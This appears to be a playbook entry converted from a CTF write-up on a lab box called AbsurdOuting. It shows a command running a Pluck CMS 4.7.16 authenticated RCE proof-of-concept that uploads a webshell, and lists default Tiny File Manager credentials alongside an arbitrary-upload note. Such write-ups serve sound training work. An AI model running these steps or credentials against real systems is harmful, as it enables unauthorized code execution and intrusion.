---
id: challenge-absurdouting-eb4909
name: AbsurdOuting
description: Pluck CMS 4.7.16 - Remote Code Execution (RCE) (Authenticated) - PHP webapps Exploit
category: web
triggers: [absurdouting, general, ctf 11]
tools: [netcat, socat, python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-822f848e2b8e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# AbsurdOuting

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-822f848e2b8e.json` (`TECH-58A1895567FE21C0`)
**Source validation:** `imported`

## When to use

- AbsurdOuting
- general
- CTF 11

## Steps

### 1. Port 80 /pluck pluck 4.7.16

Pluck CMS 4.7.16 - Remote Code Execution (RCE) (Authenticated) - PHP webapps Exploit

```bash
┌──(randark㉿kali)-[~/pocs]
└─$ python3 Pluck-CMS-Pluck-4.7.16-Theme-Upload-Remote-Code-Execution-Authenticated--POC.py {target_ip} 80 admin /pluck

Authentification was succesfull, uploading webshell

Uploaded Webshell to: http://{target_ip}:80/pluck/data/themes/shell/shell.php
```

### 2. Port 80 /tiny Tiny File Manager

默认凭据 任意文件上传 Documented artifact: admin/admin@123 user/12345

## Placeholders to review

`CMS`, `POC`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
